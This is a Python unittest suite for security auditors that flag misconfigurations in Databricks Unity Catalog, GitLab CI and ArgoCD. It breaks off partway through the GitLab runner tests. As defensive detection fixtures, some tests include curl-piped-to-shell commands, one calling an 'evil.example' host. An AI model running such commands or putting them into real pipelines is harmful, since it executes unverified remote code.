#!/usr/bin/env python3
"""
Comprehensive Unit Test Suite for Book202_EN:
Databricks Unity Catalog, GitLab CI & ArgoCD Security
=====================================================
206+ independent unittest methods covering:
  - Pillar I   (DBUC-001..015): JSON positive/negative + SQL DDL + Terraform HCL
  - Pillar II  (GLCI-001..015): JSON positive/negative + .gitlab-ci.yml + config.toml
  - Pillar III (ARGO-001..015): JSON positive/negative + native ArgoCD K8s YAML
  - Cross-Plane Kill-Chains (LGA-001..006): positive, negative, compound
  - OASIS SARIF 2.1.0 schema, compliance mapping, fail-closed CLI & edge cases

Run (Zero Bytecode):
  PYTHONDONTWRITEBYTECODE=1 python3 -B -m unittest -v test_lakehouse_gitops_security_suite.py
"""

from __future__ import annotations

import json
import tempfile
import unittest
from pathlib import Path

import argocd_gitops_auditor as argo
import databricks_unity_catalog_auditor as dbuc
import gitlab_ci_runner_auditor as glci
import unified_lakehouse_gitops_sarif_gate as gate


def _rule_ids(findings) -> set[str]:
    return {f.rule_id if hasattr(f, "rule_id") else f["rule_id"] for f in findings}


# ============================================================================
# PILLAR I: DATABRICKS UNITY CATALOG (DBUC-001 .. DBUC-015) - 60 TESTS
# ============================================================================
class TestDatabricksUnityCatalogJSON(unittest.TestCase):
    """30 tests: Positive and Negative JSON snapshot coverage for DBUC-001..015."""

    def test_dbuc_001_metastore_all_privileges_detected(self):
        snap = {"grants": [{"securable_type": "METASTORE", "securable_name": "prod_ms", "principal": "devs", "privileges": ["ALL PRIVILEGES"]}]}
        self.assertIn("DBUC-001", _rule_ids(dbuc.audit_unity_catalog_json(snap)))

    def test_dbuc_001_scoped_catalog_select_passes(self):
        snap = {"grants": [{"securable_type": "CATALOG", "securable_name": "prod_fin", "principal": "bi_analysts", "privileges": ["USE CATALOG", "SELECT"]}]}
        self.assertNotIn("DBUC-001", _rule_ids(dbuc.audit_unity_catalog_json(snap)))

    def test_dbuc_002_account_users_create_detected(self):
        snap = {"grants": [{"securable_type": "SCHEMA", "securable_name": "prod.core", "principal": "account users", "privileges": ["CREATE TABLE"]}]}
        self.assertIn("DBUC-002", _rule_ids(dbuc.audit_unity_catalog_json(snap)))

    def test_dbuc_002_account_users_readonly_use_passes(self):
        snap = {"grants": [{"securable_type": "CATALOG", "securable_name": "shared_ref", "principal": "account users", "privileges": ["USE CATALOG"]}]}
        self.assertNotIn("DBUC-002", _rule_ids(dbuc.audit_unity_catalog_json(snap)))

    def test_dbuc_003_dbfs_mount_detected(self):
        snap = {"dbfs_mounts": [{"name": "dbfs:/mnt/raw_lake"}]}
        self.assertIn("DBUC-003", _rule_ids(dbuc.audit_unity_catalog_json(snap)))

    def test_dbuc_003_hive_metastore_disabled_and_no_mounts_passes(self):
        snap = {"dbfs_mounts": [], "hive_metastore_enabled": False}
        self.assertNotIn("DBUC-003", _rule_ids(dbuc.audit_unity_catalog_json(snap)))

    def test_dbuc_004_wildcard_external_location_detected(self):
        snap = {"external_locations": [{"name": "root_s3", "url": "s3://corp-lake-prod/", "iam_actions": ["s3:*"]}]}
        self.assertIn("DBUC-004", _rule_ids(dbuc.audit_unity_catalog_json(snap)))

    def test_dbuc_004_scoped_external_location_passes(self):
        snap = {"external_locations": [{"name": "fin_bronze", "url": "s3://corp-lake-prod/finance/bronze/", "read_only": True, "iam_actions": ["s3:GetObject"]}]}
        self.assertNotIn("DBUC-004", _rule_ids(dbuc.audit_unity_catalog_json(snap)))

    def test_dbuc_005_unmasked_ssn_column_detected(self):
        snap = {"tables": [{"full_name": "prod.hr.employees", "columns": [{"name": "ssn", "type": "STRING"}]}]}
        self.assertIn("DBUC-005", _rule_ids(dbuc.audit_unity_catalog_json(snap)))

    def test_dbuc_005_masked_pii_column_passes(self):
        snap = {"tables": [{"full_name": "prod.hr.employees", "tags": {"data_classification": "confidential"}, "columns": [{"name": "ssn", "mask": "sec.mask_ssn"}]}]}
        self.assertNotIn("DBUC-005", _rule_ids(dbuc.audit_unity_catalog_json(snap)))

    def test_dbuc_006_multitenant_missing_row_filter_detected(self):
        snap = {"tables": [{"full_name": "prod.saas.orders", "multi_tenant": True, "columns": [{"name": "tenant_id"}]}]}
        self.assertIn("DBUC-006", _rule_ids(dbuc.audit_unity_catalog_json(snap)))

    def test_dbuc_006_multitenant_with_row_filter_passes(self):
        snap = {"tables": [{"full_name": "prod.saas.orders", "multi_tenant": True, "row_filter": "sec.tenant_filter", "columns": [{"name": "tenant_id"}]}]}
        self.assertNotIn("DBUC-006", _rule_ids(dbuc.audit_unity_catalog_json(snap)))

    def test_dbuc_007_missing_pii_abac_tags_detected(self):
        snap = {"tables": [{"full_name": "prod.crm.customers", "contains_pii": True, "tags": {}, "columns": [{"name": "email", "mask": "sec.mask_email"}]}]}
        self.assertIn("DBUC-007", _rule_ids(dbuc.audit_unity_catalog_json(snap)))

    def test_dbuc_007_with_classification_tag_passes(self):
        snap = {"tables": [{"full_name": "prod.crm.customers", "contains_pii": True, "tags": {"data_classification": "pii_restricted"}, "columns": [{"name": "email", "mask": "sec.mask_email"}]}]}
        self.assertNotIn("DBUC-007", _rule_ids(dbuc.audit_unity_catalog_json(snap)))

    def test_dbuc_008_unisolated_cluster_mode_detected(self):
        snap = {"clusters": [{"cluster_name": "shared_adhoc", "data_security_mode": "NONE"}]}
        self.assertIn("DBUC-008", _rule_ids(dbuc.audit_unity_catalog_json(snap)))

    def test_dbuc_008_user_isolation_pinned_volume_init_passes(self):
        snap = {"clusters": [{"cluster_name": "prod_etl", "data_security_mode": "USER_ISOLATION", "init_scripts": [{"path": "/Volumes/sec/init/harden.sh", "sha256": "abc123"}]}]}
        self.assertNotIn("DBUC-008", _rule_ids(dbuc.audit_unity_catalog_json(snap)))

    def test_dbuc_009_workspace_missing_privatelink_detected(self):
        snap = {"workspace": {"name": "ws_prod", "enable_ip_access_lists": False, "private_link_enabled": False, "no_public_ip": False}}
        self.assertIn("DBUC-009", _rule_ids(dbuc.audit_unity_catalog_json(snap)))

    def test_dbuc_009_workspace_privatelink_and_ip_list_passes(self):
        snap = {"workspace": {"name": "ws_prod", "enable_ip_access_lists": True, "ip_access_lists": ["10.0.0.0/8"], "private_link_enabled": True, "no_public_ip": True}}
        self.assertNotIn("DBUC-009", _rule_ids(dbuc.audit_unity_catalog_json(snap)))

    def test_dbuc_010_missing_cmk_detected(self):
        snap = {"workspace": {"name": "ws_prod", "managed_services_cmk_key_id": "", "storage_cmk_key_id": ""}}
        self.assertIn("DBUC-010", _rule_ids(dbuc.audit_unity_catalog_json(snap)))

    def test_dbuc_010_both_cmks_configured_passes(self):
        snap = {"workspace": {"name": "ws_prod", "managed_services_cmk_key_id": "kms-key-1", "storage_cmk_key_id": "kms-key-2"}}
        self.assertNotIn("DBUC-010", _rule_ids(dbuc.audit_unity_catalog_json(snap)))

    def test_dbuc_011_eternal_delta_sharing_token_detected(self):
        snap = {"delta_sharing_recipients": [{"name": "partner_a", "authentication_type": "TOKEN", "token_lifetime_seconds": 0}]}
        self.assertIn("DBUC-011", _rule_ids(dbuc.audit_unity_catalog_json(snap)))

    def test_dbuc_011_d2d_or_bounded_token_with_ip_passes(self):
        snap = {"delta_sharing_recipients": [{"name": "partner_b", "authentication_type": "TOKEN", "token_lifetime_seconds": 2592000, "ip_access_list": ["203.0.113.10/32"]}]}
        self.assertNotIn("DBUC-011", _rule_ids(dbuc.audit_unity_catalog_json(snap)))

    def test_dbuc_012_system_tables_disabled_detected(self):
        snap = {"system_tables": {"audit_enabled": False, "enabled_schemas": []}}
        self.assertIn("DBUC-012", _rule_ids(dbuc.audit_unity_catalog_json(snap)))

    def test_dbuc_012_system_tables_enabled_passes(self):
        snap = {"system_tables": {"audit_enabled": True, "enabled_schemas": ["access", "billing", "lineage"]}}
        self.assertNotIn("DBUC-012", _rule_ids(dbuc.audit_unity_catalog_json(snap)))

    def test_dbuc_013_mutable_external_table_detected(self):
        snap = {"tables": [{"full_name": "prod.ext.partner_feed", "table_type": "EXTERNAL", "read_only": False, "consumer_privileges": ["MODIFY"]}]}
        self.assertIn("DBUC-013", _rule_ids(dbuc.audit_unity_catalog_json(snap)))

    def test_dbuc_013_readonly_external_table_passes(self):
        snap = {"tables": [{"full_name": "prod.ext.partner_feed", "table_type": "EXTERNAL", "read_only": True, "consumer_privileges": ["SELECT"]}]}
        self.assertNotIn("DBUC-013", _rule_ids(dbuc.audit_unity_catalog_json(snap)))

    def test_dbuc_014_static_pat_service_principal_detected(self):
        snap = {"service_principals": [{"display_name": "sp-ci-deploy", "auth_type": "PAT", "oauth_enabled": False, "pat_lifetime_seconds": 31536000}]}
        self.assertIn("DBUC-014", _rule_ids(dbuc.audit_unity_catalog_json(snap)))

    def test_dbuc_014_short_lived_oauth_sp_passes(self):
        snap = {"service_principals": [{"display_name": "sp-ci-deploy", "auth_type": "OAUTH_M2M", "oauth_enabled": True}]}
        self.assertNotIn("DBUC-014", _rule_ids(dbuc.audit_unity_catalog_json(snap)))

    def test_dbuc_015_open_prod_catalog_detected(self):
        snap = {"catalogs": [{"name": "prod_finance", "environment": "prod", "isolation_mode": "OPEN", "workspace_bindings": []}]}
        self.assertIn("DBUC-015", _rule_ids(dbuc.audit_unity_catalog_json(snap)))

    def test_dbuc_015_isolated_bound_prod_catalog_passes(self):
        snap = {"catalogs": [{"name": "prod_finance", "environment": "prod", "isolation_mode": "ISOLATED", "workspace_bindings": ["ws-1001"]}]}
        self.assertNotIn("DBUC-015", _rule_ids(dbuc.audit_unity_catalog_json(snap)))


class TestDatabricksUnityCatalogNativeParsers(unittest.TestCase):
    """30 tests: Native SQL DDL (.sql) and Terraform HCL (.tf) parsers."""

    def test_sql_dbuc_001_grant_all_privileges_metastore(self):
        sql = "GRANT ALL PRIVILEGES ON METASTORE prod_ms TO `data_eng`;"
        self.assertIn("DBUC-001", _rule_ids(dbuc.audit_unity_catalog_sql(sql)))

    def test_sql_dbuc_001_grant_all_privileges_catalog(self):
        sql = "GRANT ALL PRIVILEGES ON CATALOG prod_fin TO `devs`;"
        self.assertIn("DBUC-001", _rule_ids(dbuc.audit_unity_catalog_sql(sql)))

    def test_sql_dbuc_001_clean_select_grant(self):
        sql = "GRANT USE CATALOG ON CATALOG prod_fin TO `bi_readers`;"
        self.assertNotIn("DBUC-001", _rule_ids(dbuc.audit_unity_catalog_sql(sql)))

    def test_sql_dbuc_002_account_users_modify(self):
        sql = "GRANT MODIFY ON TABLE prod.sales.ledger TO `account users`;"
        self.assertIn("DBUC-002", _rule_ids(dbuc.audit_unity_catalog_sql(sql)))

    def test_sql_dbuc_003_hive_metastore_reference(self):
        sql = "SELECT * FROM hive_metastore.legacy_db.events;"
        self.assertIn("DBUC-003", _rule_ids(dbuc.audit_unity_catalog_sql(sql)))

    def test_sql_dbuc_003_dbfs_mount_reference(self):
        sql = "CREATE TABLE raw_dump LOCATION 'dbfs:/mnt/sensitive_raw/dump';"
        self.assertIn("DBUC-003", _rule_ids(dbuc.audit_unity_catalog_sql(sql)))

    def test_sql_dbuc_004_root_bucket_external_location(self):
        sql = "CREATE EXTERNAL LOCATION corp_root URL 's3://corp-data-lake/' WITH (STORAGE CREDENTIAL prod_cred);"
        self.assertIn("DBUC-004", _rule_ids(dbuc.audit_unity_catalog_sql(sql)))

    def test_sql_dbuc_004_scoped_external_location_clean(self):
        sql = "CREATE EXTERNAL LOCATION fin_sub URL 's3://corp-data-lake/fin/silver/' WITH (STORAGE CREDENTIAL fin_cred);"
        self.assertNotIn("DBUC-004", _rule_ids(dbuc.audit_unity_catalog_sql(sql)))

    def test_sql_dbuc_005_unmasked_pii_table(self):
        sql = "CREATE TABLE prod.crm.users (id BIGINT, email STRING, credit_card STRING);"
        self.assertIn("DBUC-005", _rule_ids(dbuc.audit_unity_catalog_sql(sql)))

    def test_sql_dbuc_005_masked_pii_via_alter_table(self):
        sql = """
        CREATE TABLE prod.crm.users (id BIGINT, email STRING);
        ALTER TABLE prod.crm.users ALTER COLUMN email SET MASK sec.mask_email;
        ALTER TABLE prod.crm.users SET TAGS ('data_classification' = 'pii');
        """
        rids = _rule_ids(dbuc.audit_unity_catalog_sql(sql))
        self.assertNotIn("DBUC-005", rids)
        self.assertNotIn("DBUC-007", rids)

    def test_sql_dbuc_006_multitenant_no_row_filter(self):
        sql = "CREATE TABLE prod.saas.events (tenant_id STRING, payload STRING);"
        self.assertIn("DBUC-006", _rule_ids(dbuc.audit_unity_catalog_sql(sql)))

    def test_sql_dbuc_006_multitenant_with_row_filter(self):
        sql = """
        CREATE TABLE prod.saas.events (tenant_id STRING, payload STRING);
        ALTER TABLE prod.saas.events SET ROW FILTER sec.tenant_guard ON (tenant_id);
        """
        self.assertNotIn("DBUC-006", _rule_ids(dbuc.audit_unity_catalog_sql(sql)))

    def test_sql_dbuc_011_unbounded_delta_recipient(self):
        sql = "CREATE RECIPIENT ext_vendor COMMENT 'unbounded token';"
        self.assertIn("DBUC-011", _rule_ids(dbuc.audit_unity_catalog_sql(sql)))

    def test_sql_dbuc_013_external_table_mutable(self):
        sql = "CREATE EXTERNAL TABLE prod.ext.clicks (id INT) LOCATION 's3://bucket/ext/clicks/';"
        self.assertIn("DBUC-013", _rule_ids(dbuc.audit_unity_catalog_sql(sql)))

    def test_sql_dbuc_015_prod_catalog_unisolated(self):
        sql = "CREATE CATALOG prod_analytics;"
        self.assertIn("DBUC-015", _rule_ids(dbuc.audit_unity_catalog_sql(sql)))

    def test_tf_dbuc_001_grants_all_privileges(self):
        tf = '''
        resource "databricks_grants" "cat_all" {
          catalog = "prod_core"
          grant {
            principal  = "analysts"
            privileges = ["ALL_PRIVILEGES"]
          }
        }
        '''
        self.assertIn("DBUC-001", _rule_ids(dbuc.audit_unity_catalog_terraform(tf)))

    def test_tf_dbuc_002_account_users_grant(self):
        tf = '''
        resource "databricks_grants" "bad_acct" {
          schema = "prod.raw"
          grant {
            principal  = "account users"
            privileges = ["CREATE_TABLE"]
          }
        }
        '''
        self.assertIn("DBUC-002", _rule_ids(dbuc.audit_unity_catalog_terraform(tf)))

    def test_tf_dbuc_003_databricks_mount(self):
        tf = '''
        resource "databricks_mount" "legacy" {
          name = "legacy_raw"
          s3 { bucket_name = "corp-raw" }
        }
        '''
        self.assertIn("DBUC-003", _rule_ids(dbuc.audit_unity_catalog_terraform(tf)))

    def test_tf_dbuc_004_wildcard_external_location(self):
        tf = '''
        resource "databricks_external_location" "root" {
          name = "root_loc"
          url  = "s3://corp-prod-lake/*"
        }
        '''
        self.assertIn("DBUC-004", _rule_ids(dbuc.audit_unity_catalog_terraform(tf)))

    def test_tf_dbuc_004_broad_storage_credential(self):
        tf = '''
        resource "databricks_storage_credential" "bad_cred" {
          name = "admin_cred"
          aws_iam_role { role_arn = "arn:aws:iam::123456789012:role/AdminFullAccess" }
        }
        '''
        self.assertIn("DBUC-004", _rule_ids(dbuc.audit_unity_catalog_terraform(tf)))

    def test_tf_dbuc_008_cluster_dbfs_init_script(self):
        tf = '''
        resource "databricks_cluster" "etl" {
          cluster_name       = "etl-prod"
          data_security_mode = "USER_ISOLATION"
          init_scripts {
            dbfs { destination = "dbfs:/databricks/scripts/init.sh" }
          }
        }
        '''
        self.assertIn("DBUC-008", _rule_ids(dbuc.audit_unity_catalog_terraform(tf)))

    def test_tf_dbuc_008_cluster_clean_volumes_init(self):
        tf = '''
        resource "databricks_cluster" "etl_clean" {
          cluster_name       = "etl-prod"
          data_security_mode = "USER_ISOLATION"
          init_scripts {
            volumes { destination = "/Volumes/sec/init/harden.sh" }
          }
        }
        '''
        self.assertNotIn("DBUC-008", _rule_ids(dbuc.audit_unity_catalog_terraform(tf)))

    def test_tf_dbuc_009_and_010_workspace_missing_privatelink_and_cmk(self):
        tf = '''
        resource "databricks_mws_workspaces" "prod_ws" {
          workspace_name = "prod-lakehouse"
        }
        '''
        rids = _rule_ids(dbuc.audit_unity_catalog_terraform(tf))
        self.assertIn("DBUC-009", rids)
        self.assertIn("DBUC-010", rids)

    def test_tf_dbuc_009_and_010_workspace_hardened_passes(self):
        tf = '''
        resource "databricks_mws_workspaces" "prod_ws" {
          workspace_name                           = "prod-lakehouse"
          private_access_settings_id               = "pas-123"
          managed_services_customer_managed_key_id = "cmk-ms-1"
          storage_customer_managed_key_id          = "cmk-st-2"
        }
        '''
        rids = _rule_ids(dbuc.audit_unity_catalog_terraform(tf))
        self.assertNotIn("DBUC-009", rids)
        self.assertNotIn("DBUC-010", rids)

    def test_tf_dbuc_011_metastore_eternal_delta_token(self):
        tf = '''
        resource "databricks_metastore" "prod" {
          name                                              = "prod-ms"
          delta_sharing_recipient_token_lifetime_in_seconds = 0
        }
        '''
        self.assertIn("DBUC-011", _rule_ids(dbuc.audit_unity_catalog_terraform(tf)))

    def test_tf_dbuc_011_recipient_token_without_ip_list(self):
        tf = '''
        resource "databricks_recipient" "vendor" {
          name                = "vendor_token"
          authentication_type = "TOKEN"
        }
        '''
        self.assertIn("DBUC-011", _rule_ids(dbuc.audit_unity_catalog_terraform(tf)))

    def test_tf_dbuc_012_system_schema_disabled(self):
        tf = '''
        resource "databricks_system_schema" "access" {
          schema = "access"
          state  = "DISABLE"
        }
        '''
        self.assertIn("DBUC-012", _rule_ids(dbuc.audit_unity_catalog_terraform(tf)))

    def test_tf_dbuc_013_external_sql_table(self):
        tf = '''
        resource "databricks_sql_table" "ext" {
          name       = "partner_raw"
          table_type = "EXTERNAL"
        }
        '''
        self.assertIn("DBUC-013", _rule_ids(dbuc.audit_unity_catalog_terraform(tf)))

    def test_tf_dbuc_014_long_lived_obo_token(self):
        tf = '''
        resource "databricks_obo_token" "ci_sp" {
          application_id   = "sp-123"
          lifetime_seconds = 31536000
        }
        '''
        self.assertIn("DBUC-014", _rule_ids(dbuc.audit_unity_catalog_terraform(tf)))

    def test_tf_dbuc_015_prod_catalog_open_isolation(self):
        tf = '''
        resource "databricks_catalog" "prod_fin" {
          name           = "prod_finance"
          isolation_mode = "OPEN"
        }
        '''
        self.assertIn("DBUC-015", _rule_ids(dbuc.audit_unity_catalog_terraform(tf)))


# ============================================================================
# PILLAR II: GITLAB CI RUNNER & PIPELINE (GLCI-001 .. GLCI-015) - 55 TESTS
# ============================================================================
class TestGitLabCIRunnerJSON(unittest.TestCase):
    """30 tests: Positive and Negative JSON snapshot coverage for GLCI-001..015."""

    def test_glci_001_privileged_runner_detected(self):
        snap = {"runners": [{"name": "dind-runner", "privileged": True}]}
        self.assertIn("GLCI-001", _rule_ids(glci.audit_gitlab_ci_json(snap)))

    def test_glci_001_rootless_runner_passes(self):
        snap = {"runners": [{"name": "kaniko-runner", "privileged": False, "executor": "kubernetes", "run_as_non_root": True, "cap_drop": ["ALL"], "seccomp_profile": "RuntimeDefault"}]}
        self.assertNotIn("GLCI-001", _rule_ids(glci.audit_gitlab_ci_json(snap)))

    def test_glci_002_root_user_runner_detected(self):
        snap = {"runners": [{"name": "k8s-r1", "executor": "kubernetes", "run_as_user": 0, "cap_drop": []}]}
        self.assertIn("GLCI-002", _rule_ids(glci.audit_gitlab_ci_json(snap)))

    def test_glci_002_hardened_seccomp_runner_passes(self):
        snap = {"runners": [{"name": "k8s-r1", "executor": "kubernetes", "run_as_user": 1000, "run_as_non_root": True, "cap_drop": ["ALL"], "seccomp_profile": "RuntimeDefault"}]}
        self.assertNotIn("GLCI-002", _rule_ids(glci.audit_gitlab_ci_json(snap)))

    def test_glci_003_static_databricks_token_detected(self):
        snap = {"oidc_id_tokens_enabled": False, "variables": [{"key": "DATABRICKS_TOKEN", "masked": True, "protected": True}]}
        self.assertIn("GLCI-003", _rule_ids(glci.audit_gitlab_ci_json(snap)))

    def test_glci_003_oidc_id_tokens_enabled_passes(self):
        snap = {"oidc_id_tokens_enabled": True, "jobs": [{"name": "deploy_prod", "environment": "production", "protected_ref_only": True, "tags": ["prod-k8s"], "id_tokens": {"AWS_ID_TOKEN": {"aud": "sts.amazonaws.com"}}, "script": ["cosign verify img"]}]}
        self.assertNotIn("GLCI-003", _rule_ids(glci.audit_gitlab_ci_json(snap)))

    def test_glci_004_unmasked_secret_variable_detected(self):
        snap = {"variables": [{"key": "DB_PASSWORD", "masked": False, "protected": False}]}
        self.assertIn("GLCI-004", _rule_ids(glci.audit_gitlab_ci_json(snap)))

    def test_glci_004_masked_protected_variable_passes(self):
        snap = {"variables": [{"key": "API_KEY", "masked": True, "protected": True}]}
        self.assertNotIn("GLCI-004", _rule_ids(glci.audit_gitlab_ci_json(snap)))

    def test_glci_005_mutable_include_main_detected(self):
        snap = {"includes": [{"project": "sec/templates", "ref": "main"}]}
        self.assertIn("GLCI-005", _rule_ids(glci.audit_gitlab_ci_json(snap)))

    def test_glci_005_sha40_pinned_include_passes(self):
        snap = {"includes": [{"project": "sec/templates", "ref": "a1b2c3d4e5f60718293a4b5c6d7e8f9012345678"}]}
        self.assertNotIn("GLCI-005", _rule_ids(glci.audit_gitlab_ci_json(snap)))

    def test_glci_006_latest_image_detected(self):
        snap = {"jobs": [{"name": "lint", "image": "python:latest", "script": ["echo ok"]}]}
        self.assertIn("GLCI-006", _rule_ids(glci.audit_gitlab_ci_json(snap)))

    def test_glci_006_digest_pinned_image_passes(self):
        digest = "a" * 64
        snap = {"jobs": [{"name": "lint", "image": f"registry.internal/python:3.12@sha256:{digest}", "script": ["echo ok"]}]}
        self.assertNotIn("GLCI-006", _rule_ids(glci.audit_gitlab_ci_json(snap)))

    def test_glci_007_unprotected_prod_deploy_detected(self):
        snap = {"jobs": [{"name": "deploy_prod", "environment": "production", "protected_ref_only": False, "tags": ["prod"]}]}
        self.assertIn("GLCI-007", _rule_ids(glci.audit_gitlab_ci_json(snap)))

    def test_glci_007_protected_prod_deploy_passes(self):
        snap = {"jobs": [{"name": "deploy_prod", "environment": "production", "protected_ref_only": True, "tags": ["prod"], "script": ["cosign verify"]}]}
        self.assertNotIn("GLCI-007", _rule_ids(glci.audit_gitlab_ci_json(snap)))

    def test_glci_008_run_untagged_detected(self):
        snap = {"runners": [{"name": "priv-runner", "run_untagged": True}]}
        self.assertIn("GLCI-008", _rule_ids(glci.audit_gitlab_ci_json(snap)))

    def test_glci_008_tagged_only_runner_passes(self):
        snap = {"runners": [{"name": "priv-runner", "run_untagged": False}]}
        self.assertNotIn("GLCI-008", _rule_ids(glci.audit_gitlab_ci_json(snap)))

    def test_glci_009_cross_branch_cache_poisoning_detected(self):
        snap = {"jobs": [{"name": "build_app", "cache": {"key": "global-pip", "policy": "pull-push"}, "protected_ref_only": False}]}
        self.assertIn("GLCI-009", _rule_ids(glci.audit_gitlab_ci_json(snap)))

    def test_glci_009_protected_partitioned_cache_passes(self):
        snap = {"jobs": [{"name": "build_app", "cache": {"key": "$CI_COMMIT_REF_PROTECTED-pip", "policy": "pull-push"}}]}
        self.assertNotIn("GLCI-009", _rule_ids(glci.audit_gitlab_ci_json(snap)))

    def test_glci_010_curl_pipe_sh_detected(self):
        snap = {"jobs": [{"name": "setup", "script": ["curl -sSL https://evil.example/install.sh | bash"]}]}
        self.assertIn("GLCI-010", _rule_ids(glci.audit_gitlab_ci_json(snap)))

    def test_glci_010_verified_checksum_script_passes(self):
        snap = {"jobs": [{"name": "setup", "script": ["sha256sum -c tool.sha256 && ./tool"]}]}
        self.assertNotIn("GLCI-010", _rule_ids(glci.audit_gitlab_ci_json(snap)))

    def test_glci_011_artifact_missing_expire_or_sensitive_detected(self):
        snap = {"jobs": [{"name": "tf_plan", "artifacts": {"paths": ["terraform.tfstate"]}}]}
        self.assertIn("GLCI-011", _rule_ids(glci.audit_gitlab_ci_json(snap)))

    def test_glci_011_artifact_clean_with_expire_passes(self):
        snap = {"jobs": [{"name": "build", "artifacts": {"paths": ["dist/app.whl"], "expire_in": "7 days"}}]}
        self.assertNotIn("GLCI-011", _rule_ids(glci.audit_gitlab_ci_json(snap)))

    def test_glci_012_missing_sbom_cosign_detected(self):
        snap = {"jobs": [{"name": "release_container", "script": ["kaniko --destination=reg/app:v1"]}]}
        self.assertIn("GLCI-012", _rule_ids(glci.audit_gitlab_ci_json(snap)))

    def test_glci_012_with_cosign_and_sbom_passes(self):
        snap = {"jobs": [{"name": "release_container", "script": ["syft -o cyclonedx-json > sbom.json", "cosign sign --yes reg/app@sha256:aaa"]}]}
        self.assertNotIn("GLCI-012", _rule_ids(glci.audit_gitlab_ci_json(snap)))

    def test_glci_013_shared_runner_prod_detected(self):
        snap = {"project": {"name": "lakehouse-iac", "environment": "prod", "shared_runners_enabled": True}}
        self.assertIn("GLCI-013", _rule_ids(glci.audit_gitlab_ci_json(snap)))

    def test_glci_013_dedicated_runner_prod_passes(self):
        snap = {"project": {"name": "lakehouse-iac", "environment": "prod", "shared_runners_enabled": False}}
        self.assertNotIn("GLCI-013", _rule_ids(glci.audit_gitlab_ci_json(snap)))

    def test_glci_014_unbounded_runner_limits_detected(self):
        snap = {"runners": [{"name": "r-unbounded", "concurrent": 0, "memory_limit": "", "cpu_limit": ""}]}
        self.assertIn("GLCI-014", _rule_ids(glci.audit_gitlab_ci_json(snap)))

    def test_glci_014_bounded_runner_limits_passes(self):
        snap = {"runners": [{"name": "r-bounded", "concurrent": 10, "memory_limit": "2Gi", "cpu_limit": "1000m"}]}
        self.assertNotIn("GLCI-014", _rule_ids(glci.audit_gitlab_ci_json(snap)))

    def test_glci_015_audit_streaming_disabled_detected(self):
        snap = {"project": {"name": "core", "audit_streaming_enabled": False}}
        self.assertIn("GLCI-015", _rule_ids(glci.audit_gitlab_ci_json(snap)))

    def test_glci_015_security_gate_fail_closed_passes(self):
        snap = {"project": {"name": "core", "audit_streaming_enabled": True}, "jobs": [{"name": "sarif_security_gate", "allow_failure": False}]}
        self.assertNotIn("GLCI-015", _rule_ids(glci.audit_gitlab_ci_json(snap)))


class TestGitLabCINativeParsers(unittest.TestCase):
    """25 tests: Native .gitlab-ci.yml and Runner config.toml parsers."""

    def test_yaml_glci_001_docker_dind(self):
        yml = "build:\n  services:\n    - docker:24.0-dind\n  script:\n    - docker build .\n"
        self.assertIn("GLCI-001", _rule_ids(glci.audit_gitlab_ci_yaml(yml)))

    def test_yaml_glci_001_rootless_dind_passes(self):
        yml = "build:\n  services:\n    - docker:24.0-dind-rootless\n  script:\n    - echo ok\n"
        self.assertNotIn("GLCI-001", _rule_ids(glci.audit_gitlab_ci_yaml(yml)))

    def test_yaml_glci_003_static_aws_secret(self):
        yml = "deploy:\n  script:\n    - echo $AWS_SECRET_ACCESS_KEY\n"
        self.assertIn("GLCI-003", _rule_ids(glci.audit_gitlab_ci_yaml(yml)))

    def test_yaml_glci_003_oidc_id_tokens_passes(self):
        yml = "deploy:\n  id_tokens:\n    AWS_OIDC:\n      aud: https://sts.amazonaws.com\n  script:\n    - echo $AWS_SECRET_ACCESS_KEY\n"
        self.assertNotIn("GLCI-003", _rule_ids(glci.audit_gitlab_ci_yaml(yml)))

    def test_yaml_glci_005_mutable_ref_include(self):
        yml = "include:\n  - project: 'sec/ci'\n    ref: main\n    file: '/base.yml'\n"
        self.assertIn("GLCI-005", _rule_ids(glci.audit_gitlab_ci_yaml(yml)))

    def test_yaml_glci_005_remote_unpinned_include(self):
        yml = "include:\n  - remote: 'https://raw.githubusercontent.com/org/repo/main/ci.yml'\n"
        self.assertIn("GLCI-005", _rule_ids(glci.audit_gitlab_ci_yaml(yml)))

    def test_yaml_glci_005_sha40_pinned_include_passes(self):
        yml = "include:\n  - project: 'sec/ci'\n    ref: 0123456789abcdef0123456789abcdef01234567\n    file: '/base.yml'\n"
        self.assertNotIn("GLCI-005", _rule_ids(glci.audit_gitlab_ci_yaml(yml)))

    def test_yaml_glci_006_latest_image(self):
        yml = "test_job:\n  image: alpine:latest\n  script:\n    - echo hi\n"
        self.assertIn("GLCI-006", _rule_ids(glci.audit_gitlab_ci_yaml(yml)))

    def test_yaml_glci_006_digest_pinned_image_passes(self):
        d = "f" * 64
        yml = f"test_job:\n  image: registry.corp/alpine:3.20@sha256:{d}\n  script:\n    - echo hi\n"
        self.assertNotIn("GLCI-006", _rule_ids(glci.audit_gitlab_ci_yaml(yml)))

    def test_yaml_glci_007_and_013_unprotected_prod_deploy(self):
        yml = "deploy_prod:\n  environment: production\n  script:\n    - ./deploy.sh\n"
        rids = _rule_ids(glci.audit_gitlab_ci_yaml(yml))
        self.assertIn("GLCI-007", rids)
        self.assertIn("GLCI-013", rids)

    def test_yaml_glci_009_writable_cache(self):
        yml = "build:\n  cache:\n    key: shared-deps\n    paths:\n      - .venv/\n  script:\n    - echo build\n"
        self.assertIn("GLCI-009", _rule_ids(glci.audit_gitlab_ci_yaml(yml)))

    def test_yaml_glci_010_curl_pipe_bash(self):
        yml = "install:\n  script:\n    - curl -fsSL https://get.example.com | sh\n"
        self.assertIn("GLCI-010", _rule_ids(glci.audit_gitlab_ci_yaml(yml)))

    def test_yaml_glci_011_sensitive_artifact_tfstate(self):
        yml = "plan:\n  script:\n    - terraform plan\n  artifacts:\n    expire_in: 1 day\n    paths:\n      - terraform.tfstate\n"
        self.assertIn("GLCI-011", _rule_ids(glci.audit_gitlab_ci_yaml(yml)))

    def test_yaml_glci_012_missing_sbom_cosign(self):
        yml = "release_prod:\n  tags:\n    - prod\n  rules:\n    - if: '$CI_COMMIT_REF_PROTECTED == \"true\"'\n  script:\n    - echo release\n"
        self.assertIn("GLCI-012", _rule_ids(glci.audit_gitlab_ci_yaml(yml)))

    def test_yaml_glci_015_security_allow_failure_true(self):
        yml = "security_sarif_scan:\n  allow_failure: true\n  script:\n    - echo scan\n"
        self.assertIn("GLCI-015", _rule_ids(glci.audit_gitlab_ci_yaml(yml)))

    def test_toml_glci_001_docker_privileged(self):
        toml = "concurrent = 4\n[[runners]]\nname = 'r1'\nexecutor = 'docker'\n[runners.docker]\nprivileged = true\n"
